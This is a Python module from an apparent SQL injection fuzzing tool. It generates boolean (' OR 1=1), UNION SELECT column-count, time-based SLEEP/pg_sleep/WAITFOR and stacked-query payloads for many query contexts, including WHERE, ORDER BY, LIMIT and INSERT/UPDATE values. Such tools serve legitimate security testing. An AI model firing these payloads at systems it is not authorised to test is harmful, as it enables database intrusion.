"""Per-context payload builders.

Each builder takes (db, delay, aggressive) and returns a list of Payload objects
tagged with their technique and whether they are time-based. The engine selects
the builder by context name and filters by the requested technique afterwards.

Design: a payload is `prefix + body + comment`. Bodies come from conditions.py
(which encodes the per-DBMS viability rules); prefixes from wrappers.py; comment
terminators from comments.py. Builders use explicit loops on purpose so the
context logic stays readable.
"""

from typing import Callable, Dict, List

from injfuzz.core.models import Payload
from injfuzz.engines.sqli import primitives as P
from injfuzz.engines.sqli import wrappers
from injfuzz.engines.sqli.comments import comment_styles
from injfuzz.engines.sqli.conditions import (
    boolean_pairs,
    concat_op,
    inline_time_conditions,
    order_by_time_exprs,
    stacked_delay,
    time_expr,
)

# How many trailing-column variants the INSERT/UPDATE builders try.
_VALUE_DEPTH = {"minimal": 1, "normal": 2, "exhaustive": 3}


# Canonical context order (used by --list-contexts and --context csv expansion).
CONTEXTS = [
    "where_string",
    "where_numeric",
    "where_parenthesized",
    "select_expr",
    "order_by_expr",
    "order_by_identifier",
    "order_by_direction",
    "group_by_expr",
    "having_boolean",
    "limit_offset",
    "in_list_string",
    "in_list_numeric",
    "like_pattern",
    "insert_value_string",
    "insert_value_numeric",
    "update_value_string",
    "update_value_numeric",
    "stacked_query",
    "json_string",
    "identifier_column",
    "identifier_table",
    "function_argument",
    "generic_breakout",
]


def _p(text: str, technique: str, db: str, context: str, time_based: bool) -> Payload:
    return Payload(text=text, technique=technique, dbms=db, context=context,
                   time_based=time_based)


# --------------------------------------------------------------------------
# Reusable builders
# --------------------------------------------------------------------------
def _boolean_injection(db, context, prefixes, syntax_probes, delay, aggressive,
                       connectors=("OR", "AND")):
    """time + boolean + syntax payloads for an inline `<prefix> OR <cond>` context."""
    out: List[Payload] = []
    comments = comment_styles(db, aggressive)
    times = inline_time_conditions(db, delay)
    for prefix in prefixes:
        for comment in comments:
            for connector in connectors:
                for cond in times:
                    out.append(_p("%s %s %s%s" % (prefix, connector, cond, comment),
                                  "time", db, context, True))
                for boolean_cond, _truth in boolean_pairs():
                    out.append(_p("%s %s %s%s" % (prefix, connector, boolean_cond, comment),
                                  "boolean", db, context, False))
    for probe in syntax_probes:
        out.append(_p(probe, "syntax", db, context, False))
    return out


def _union_probes(db, context, prefixes, aggressive):
    """UNION SELECT NULL,... column-count probes for SELECT-compatible contexts."""
    out: List[Payload] = []
    comments = comment_styles(db, aggressive)
    max_cols = {"minimal": 3, "normal": 6, "exhaustive": 12}[aggressive]
    for prefix in prefixes:
        for comment in comments:
            for n in range(1, max_cols + 1):
                cols = ",".join(["NULL"] * n)
                out.append(_p("%s UNION SELECT %s%s" % (prefix, cols, comment),
                              "union_probe", db, context, False))
    return out


def _expression_payloads(db, context, delay):
    """time + fallback payloads for an expression slot (SELECT list, function arg)."""
    out: List[Payload] = []
    for texpr in time_expr(db, delay):
        out.append(_p(texpr, "time", db, context, True))
        out.append(_p("(SELECT %s)" % texpr, "time", db, context, True))
        out.append(_p("CASE WHEN 1=1 THEN %s ELSE 1 END" % texpr, "time", db, context, True))
    for fallback in ["1", "1+1", "NULL",
                     "CASE WHEN 1=1 THEN 1 ELSE 2 END",
                     "CASE WHEN 1=2 THEN 1 ELSE 2 END"]:
        out.append(_p(fallback, "boolean", db, context, False))
    return out


# --------------------------------------------------------------------------
# WHERE family
# --------------------------------------------------------------------------
def _where_string(db, delay, aggressive):
    out = _boolean_injection(db, "where_string", wrappers.where_string(aggressive),
                             ["'", '"'], delay, aggressive)
    out += _union_probes(db, "where_string", ["'", "-1'"], aggressive)
    return out


def _where_numeric(db, delay, aggressive):
    out = _boolean_injection(db, "where_numeric", wrappers.where_numeric(aggressive),
                             ["'", '"', ")"], delay, aggressive)
    out += _union_probes(db, "where_numeric", ["1", "-1"], aggressive)
    return out


def _where_parenthesized(db, delay, aggressive):
    return _boolean_injection(db, "where_parenthesized",
                              wrappers.where_parenthesized(aggressive),
                              ["'", '"', ")", "))"], delay, aggressive)


def _in_list_string(db, delay, aggressive):
    out = _boolean_injection(db, "in_list_string", wrappers.in_list_string(aggressive),
                             ["'", "')"], delay, aggressive)
    out += _union_probes(db, "in_list_string", ["'x')"], aggressive)
    return out


def _in_list_numeric(db, delay, aggressive):
    out = _boolean_injection(db, "in_list_numeric", wrappers.in_list_numeric(aggressive),
                             [")", "))"], delay, aggressive)
    out += _union_probes(db, "in_list_numeric", ["1)"], aggressive)
    return out


def _like_pattern(db, delay, aggressive):
    out = _boolean_injection(db, "like_pattern", wrappers.like_pattern(aggressive),
                             ["%'", "%"], delay, aggressive)
    for probe in ["%", "_", "%%"]:
        out.append(_p(probe, "syntax", db, "like_pattern", False))
    return out


def _json_string(db, delay, aggressive):
    out: List[Payload] = []
    comments = comment_styles(db, aggressive)
    times = inline_time_conditions(db, delay)
    for prefix in wrappers.json_string(aggressive):
        for comment in comments:
            for connector in ("OR", "AND"):
                for cond in times:
                    out.append(_p("%s %s %s%s" % (prefix, connector, cond, comment),
                                  "time", db, "json_string", True))
                for boolean_cond, _truth in boolean_pairs():
                    out.append(_p("%s %s %s%s" % (prefix, connector, boolean_cond, comment),
                                  "boolean", db, "json_string", False))
    for probe in ['\\"', '\\"}']:
        out.append(_p(probe, "syntax", db, "json_string", False))
    return out


# --------------------------------------------------------------------------
# Expression / SELECT
# --------------------------------------------------------------------------
def _select_expr(db, delay, aggressive):
    return _expression_payloads(db, "select_expr", delay)


def _function_argument(db, delay, aggressive):
    out = _expression_payloads(db, "function_argument", delay)
    for fallback in ["''"]:
        out.append(_p(fallback, "boolean", db, "function_argument", False))
    for comment in comment_styles(db, aggressive):
        out.append(_p("' OR 1=1%s" % comment, "boolean", db, "function_argument", False))
        out.append(_p("' OR 1=2%s" % comment, "boolean", db, "function_argument", False))
    return out


def _group_by_expr(db, delay, aggressive):
    out: List[Payload] = []
    comments = comment_styles(db, aggressive)
    for comment in comments:
        for texpr in time_expr(db, delay):
            out.append(_p("%s%s" % (texpr, comment), "time", db, "group_by_expr", True))
            out.append(_p("CASE WHEN 1=1 THEN %s ELSE 1 END%s" % (texpr, comment),
                          "time", db, "group_by_expr", True))
        for fallback in ["1", "2", "1,2",
                         "CASE WHEN 1=1 THEN 1 ELSE 2 END",
                         "CASE WHEN 1=2 THEN 1 ELSE 2 END"]:
            out.append(_p("%s%s" % (fallback, comment), "sort_diff", db, "group_by_expr", False))
    return out


def _having_boolean(db, delay, aggressive):
    out: List[Payload] = []
    comments = comment_styles(db, aggressive)
    times = inline_time_conditions(db, delay)
    for comment in comments:
        for cond in times:
            out.append(_p("1=1 AND %s%s" % (cond, comment), "time", db, "having_boolean", True))
            out.append(_p("1=1 OR %s%s" % (cond, comment), "time", db, "having_boolean", True))
            out.append(_p("COUNT(*)>0 AND %s%s" % (cond, comment),
                          "time", db, "having_boolean", True))
        for fallback in ["1=1", "1=2", "COUNT(*)>0", "COUNT(*)<0"]:
            out.append(_p("%s%s" % (fallback, comment), "boolean", db, "having_boolean", False))
    return out


# --------------------------------------------------------------------------
# ORDER BY family
# --------------------------------------------------------------------------
def _order_by_expr(db, delay, aggressive):
    out: List[Payload] = []
    comments = comment_styles(db, aggressive)
    for comment in comments:
        for texpr in order_by_time_exprs(db, delay):
            out.append(_p("%s%s" % (texpr, comment), "time", db, "order_by_expr", True))
            out.append(_p("1,%s%s" % (texpr, comment), "time", db, "order_by_expr", True))
            out.append(_p("CASE WHEN 1=1 THEN %s ELSE 1 END%s" % (texpr, comment),
                          "time", db, "order_by_expr", True))
        # MSSQL/Sybase can't delay inline in ORDER BY -> stacked WAITFOR.
        stacked = stacked_delay(db, delay)
        if stacked is not None and P.family(db) == "mssql":
            out.append(_p("1; %s%s" % (stacked, comment), "stacked", db, "order_by_expr", True))
        for sort_diff in ["1", "2", "1 ASC", "1 DESC",
                          "CASE WHEN 1=1 THEN 1 ELSE 2 END",
                          "CASE WHEN 1=2 THEN 1 ELSE 2 END"]:
            out.append(_p("%s%s" % (sort_diff, comment), "sort_diff", db, "order_by_expr", False))
    return out


def _order_by_identifier(db, delay, aggressive):
    out: List[Payload] = []
    comments = comment_styles(db, aggressive)
    times = inline_time_conditions(db, delay)
    stacked = stacked_delay(db, delay)
    for comment in comments:
        for close in ["`)", '")']:
            out.append(_p("%s OR 1=1%s" % (close, comment),
                          "boolean", db, "order_by_identifier", False))
            for cond in times:
                out.append(_p("%s OR %s%s" % (close, cond, comment),
                              "time", db, "order_by_identifier", True))
        if stacked is not None:
            out.append(_p("]; %s%s" % (stacked, comment),
                          "stacked", db, "order_by_identifier", True))
    # Plain identifier / sort-differential fallbacks (no comment).
    for ident in ["id", "username", "1", "2", "1 ASC", "1 DESC",
                  "CASE WHEN 1=1 THEN 1 ELSE 2 END", "CASE WHEN 1=2 THEN 1 ELSE 2 END"]:
        out.append(_p(ident, "sort_diff", db, "order_by_identifier", False))
    for probe in ["'", '"', "`", "]", ")", "))"]:
        out.append(_p(probe, "syntax", db, "order_by_identifier", False))
    return out


def _order_by_direction(db, delay, aggressive):
    out: List[Payload] = []
    comments = comment_styles(db, aggressive)
    for token in ["ASC", "DESC", "ASC NULLS FIRST", "DESC NULLS LAST"]:
        out.append(_p(token, "sort_diff", db, "order_by_direction", False))
    stacked = stacked_delay(db, delay)
    for comment in comments:
        for texpr in order_by_time_exprs(db, delay):
            out.append(_p("ASC, %s%s" % (texpr, comment), "time", db, "order_by_direction", True))
            out.append(_p("DESC, %s%s" % (texpr, comment), "time", db, "order_by_direction", True))
        if stacked is not None:
            out.append(_p("ASC; %s%s" % (stacked, comment),
                          "stacked", db, "order_by_direction", True))
            out.append(_p("DESC; %s%s" % (stacked, comment),
                          "stacked", db, "order_by_direction", True))
    for probe in ["'", '"', ";", ",", ")"]:
        out.append(_p(probe, "syntax", db, "order_by_direction", False))
    return out


# --------------------------------------------------------------------------
# LIMIT / OFFSET
# --------------------------------------------------------------------------
def _limit_offset(db, delay, aggressive):
    out: List[Payload] = []
    comments = comment_styles(db, aggressive)
    fam = P.family(db)
    for comment in comments:
        if fam == "mysql":
            out.append(_p("1 OFFSET IF(1=1,SLEEP(%d),0)%s" % (delay, comment),
                          "time", db, "limit_offset", True))
            out.append(_p("1 PROCEDURE ANALYSE(EXTRACTVALUE(1,CONCAT(0x3a,SLEEP(%d))),1)%s"
                          % (delay, comment), "time", db, "limit_offset", True))
        elif fam == "postgres":
            out.append(_p("1 OFFSET (SELECT 1 FROM pg_sleep(%d))%s" % (delay, comment),
                          "time", db, "limit_offset", True))
        elif fam == "mssql":
            stacked = stacked_delay(db, delay)
            out.append(_p("1; %s%s" % (stacked, comment), "stacked", db, "limit_offset", True))
        for fallback in ["0", "1", "10", "999999999", "-1", "1+1",
                         "CASE WHEN 1=1 THEN 1 ELSE 2 END",
                         "CASE WHEN 1=2 THEN 1 ELSE 2 END"]:
            out.append(_p("%s%s" % (fallback, comment), "boolean", db, "limit_offset", False))
    return out


# --------------------------------------------------------------------------
# Stacked queries
# --------------------------------------------------------------------------
def _stacked_query(db, delay, aggressive):
    out: List[Payload] = []
    comments = comment_styles(db, aggressive)
    stacked = stacked_delay(db, delay)
    for comment in comments:
        if stacked is not None:
            for prefix in wrappers.stacked(aggressive):
                out.append(_p("%s; %s%s" % (prefix, stacked, comment),
                              "stacked", db, "stacked_query", True))
    for probe in ["'", '"', ";", ");"]:
        out.append(_p(probe, "syntax", db, "stacked_query", False))
    return out


# --------------------------------------------------------------------------
# INSERT / UPDATE values
# --------------------------------------------------------------------------
def _pad(filler, count):
    """A leading-comma run of `count` filler values, e.g. (',', \"''\", 2) -> \",'',''\"."""
    return "".join("," + filler for _ in range(count))


def _insert_value_string(db, context, delay, aggressive, depth):
    """INSERT ... VALUES ('<here>', ...). The tuple shape (column count, our
    position, whether stacking is allowed) is unknown, so spray every plausible
    shape: inline concat (shape-independent), a column-completion *sweep* over
    1..depth trailing columns with both `''` and `1` fillers, breakout+stacked,
    and bare breakouts (valid when we are the last value)."""
    out: List[Payload] = []
    comments = comment_styles(db, aggressive)
    texprs = time_expr(db, delay)
    op = concat_op(db)
    stacked = stacked_delay(db, delay)
    # Type-agnostic fillers only: NULL (valid for any type) and '' (NOT NULL strings).
    fillers = ["NULL", "''"]
    for comment in comments:
        for texpr in texprs:
            # 1. Inline concat: stays a string value, no paren/column assumptions.
            out.append(_p("'%s(%s)%s'" % (op, texpr, op), "time", db, context, True))
            # 2. Column-completion sweep: graft the delay among k trailing values
            #    (k = 1..depth) and close the paren. Tries delay last and first,
            #    with empty-string and `1` fillers, to match an INSERT of any width.
            for k in range(1, depth + 1):
                for filler in fillers:
                    pad = _pad(filler, k - 1)
                    # Delay FIRST is weakly-dominant: SQL engines that evaluate the
                    # value list left-to-right and abort on the first error will have
                    # already run the delay before any later filler can fail. Emit it
                    # first; the delay-last variant follows as a fallback.
                    out.append(_p("',(%s)%s)%s" % (texpr, pad, comment),
                                  "time", db, context, True))
                    out.append(_p("'%s,(%s))%s" % (pad, texpr, comment),
                                  "time", db, context, True))
        # 3. Breakout + stacked statement, closing after k trailing columns (k=0..depth-1).
        if stacked is not None:
            for k in range(0, depth):
                for filler in fillers:
                    pad = _pad(filler, k)
                    out.append(_p("'%s); %s%s" % (pad, stacked, comment),
                                  "stacked", db, context, True))
        # 4. Bare breakouts: valid when we are the LAST value; otherwise a column-
        #    count error (still useful for error-based detection).
        out.append(_p("')%s" % comment, "syntax", db, context, False))
        out.append(_p("'))%s" % comment, "syntax", db, context, False))
        out.append(_p("'%s" % comment, "syntax", db, context, False))
        out.append(_p("' OR 1=1%s" % comment, "boolean", db, context, False))
    for probe in ["'", "')", "',", "','"]:
        out.append(_p(probe, "syntax", db, context, False))
    return out


def _update_value_string(db, context, delay, aggressive, depth):
    """UPDATE ... SET col='<here>' ... There is no VALUES paren, so inline concat
    is the shape-independent timing primitive; stacking and a tail-comment cover
    the rest. (depth is unused: UPDATE has no column tuple to complete.)"""
    out: List[Payload] = []
    comments = comment_styles(db, aggressive)
    texprs = time_expr(db, delay)
    op = concat_op(db)
    stacked = stacked_delay(db, delay)
    for comment in comments:
        for texpr in texprs:
            out.append(_p("'%s(%s)%s'" % (op, texpr, op), "time", db, context, True))
        if stacked is not None:
            out.append(_p("'; %s%s" % (stacked, comment), "stacked", db, context, True))
            out.append(_p("'); %s%s" % (stacked, comment), "stacked", db, context, True))
        out.append(_p("' OR 1=1%s" % comment, "boolean", db, context, False))
        out.append(_p("'%s" % comment, "syntax", db, context, False))
    for probe in ["'", "';"]:
        out.append(_p(probe, "syntax", db, context, False))
    return out


def _insert_value_numeric(db, context, delay, aggressive, depth):
    """INSERT ... VALUES (<here>, ...) with an unquoted numeric value."""
    out: List[Payload] = []
    comments = comment_styles(db, aggressive)
    texprs = time_expr(db, delay)
    stacked = stacked_delay(db, delay)
    # Type-agnostic fillers only (no integer literals that assume a numeric column).
    fillers = ["NULL", "''"]
    for comment in comments:
        for texpr in texprs:
            # A bracketed expression is itself a valid value -> shape-independent.
            out.append(_p("(%s)" % texpr, "time", db, context, True))
            out.append(_p("1+(%s)" % texpr, "time", db, context, True))
            for k in range(1, depth + 1):
                for filler in fillers:
                    pad = _pad(filler, k - 1)
                    # Delay first (weakly-dominant, see _insert_value_string), then last.
                    out.append(_p("1,(%s)%s)%s" % (texpr, pad, comment),
                                  "time", db, context, True))
                    out.append(_p("1%s,(%s))%s" % (pad, texpr, comment),
                                  "time", db, context, True))
        if stacked is not None:
            for k in range(0, depth):
                for filler in fillers:
                    pad = _pad(filler, k)
                    out.append(_p("1%s); %s%s" % (pad, stacked, comment),
                                  "stacked", db, context, True))
        out.append(_p("1)%s" % comment, "syntax", db, context, False))
    for fallback in ["1", "0", "-1", "1+1"]:
        out.append(_p(fallback, "boolean", db, context, False))
    return out


def _update_value_numeric(db, context, delay, aggressive, depth):
    """UPDATE ... SET col=<here> ... with an unquoted numeric value."""
    out: List[Payload] = []
    comments = comment_styles(db, aggressive)
    texprs = time_expr(db, delay)
    stacked = stacked_delay(db, delay)
    for comment in comments:
        for texpr in texprs:
            out.append(_p("(%s)" % texpr, "time", db, context, True))
            out.append(_p("1+(%s)" % texpr, "time", db, context, True))
        if stacked is not None:
            out.append(_p("1; %s%s" % (stacked, comment), "stacked", db, context, True))
        out.append(_p("1 OR 1=1%s" % comment, "boolean", db, context, False))
    for fallback in ["1", "0", "-1"]:
        out.append(_p(fallback, "boolean", db, context, False))
    return out


# --------------------------------------------------------------------------
# Identifiers
# --------------------------------------------------------------------------
def _identifier(db, context, idents, breakout_kw, delay, aggressive):
    out: List[Payload] = []
    comments = comment_styles(db, aggressive)
    times = inline_time_conditions(db, delay)
    stacked = stacked_delay(db, delay)
    for ident in idents:
        out.append(_p(ident, "sort_diff", db, context, False))
    for comment in comments:
        for close in ["`)", '")']:
            for cond in times:
                out.append(_p("%s %s %s%s" % (close, breakout_kw, cond, comment),
                              "time", db, context, True))
        if stacked is not None:
            out.append(_p("]; %s%s" % (stacked, comment), "stacked", db, context, True))
    for probe in ["'", '"', "`", "]", ")"]:
        out.append(_p(probe, "syntax", db, context, False))
    return out


def _identifier_column(db, delay, aggressive):
    idents = ["id", "username", "column_name", "*", "1", "NULL", "`id`", '"id"', "[id]"]
    return _identifier(db, "identifier_column", idents, "OR", delay, aggressive)


def _identifier_table(db, delay, aggressive):
    idents = ["users", "user", "accounts", "dual", "information_schema.tables"]
    return _identifier(db, "identifier_table", idents, "WHERE", delay, aggressive)


# --------------------------------------------------------------------------
# Generic
# --------------------------------------------------------------------------
def _generic_breakout(db, delay, aggressive):
    out: List[Payload] = []
    comments = comment_styles(db, aggressive)
    times = inline_time_conditions(db, delay)
    for probe in ["'", '"', "`", "')", '")', "`)", "'))", '"))', "`))", ";", ");", "));"]:
        out.append(_p(probe, "syntax", db, "generic_breakout", False))
    for prefix in wrappers.generic(aggressive):
        for comment in comments:
            for cond in times:
                out.append(_p("%s OR %s%s" % (prefix, cond, comment),
                              "time", db, "generic_breakout", True))
            for boolean_cond, _truth in boolean_pairs():
                out.append(_p("%s OR %s%s" % (prefix, boolean_cond, comment),
                              "boolean", db, "generic_breakout", False))
    return out


# --------------------------------------------------------------------------
# Dispatch table: context name -> builder(db, delay, aggressive)
# --------------------------------------------------------------------------
BUILDERS: Dict[str, Callable[..., List[Payload]]] = {
    "where_string": _where_string,
    "where_numeric": _where_numeric,
    "where_parenthesized": _where_parenthesized,
    "select_expr": _select_expr,
    "order_by_expr": _order_by_expr,
    "order_by_identifier": _order_by_identifier,
    "order_by_direction": _order_by_direction,
    "group_by_expr": _group_by_expr,
    "having_boolean": _having_boolean,
    "limit_offset": _limit_offset,
    "in_list_string": _in_list_string,
    "in_list_numeric": _in_list_numeric,
    "like_pattern": _like_pattern,
    "stacked_query": _stacked_query,
    "json_string": _json_string,
    "identifier_column": _identifier_column,
    "identifier_table": _identifier_table,
    "function_argument": _function_argument,
    "generic_breakout": _generic_breakout,
}


# Value contexts take an explicit column-completion depth (from --columns or, if
# unset, the aggressiveness default).
VALUE_BUILDERS: Dict[str, Callable[..., List[Payload]]] = {
    "insert_value_string": _insert_value_string,
    "insert_value_numeric": _insert_value_numeric,
    "update_value_string": _update_value_string,
    "update_value_numeric": _update_value_numeric,
}


def build(context: str, db: str, delay: int, aggressive: str,
          columns: int = None) -> List[Payload]:
    if context in VALUE_BUILDERS:
        depth = columns if columns else _VALUE_DEPTH[aggressive]
        return VALUE_BUILDERS[context](db, context, delay, aggressive, depth)
    return BUILDERS[context](db, delay, aggressive)
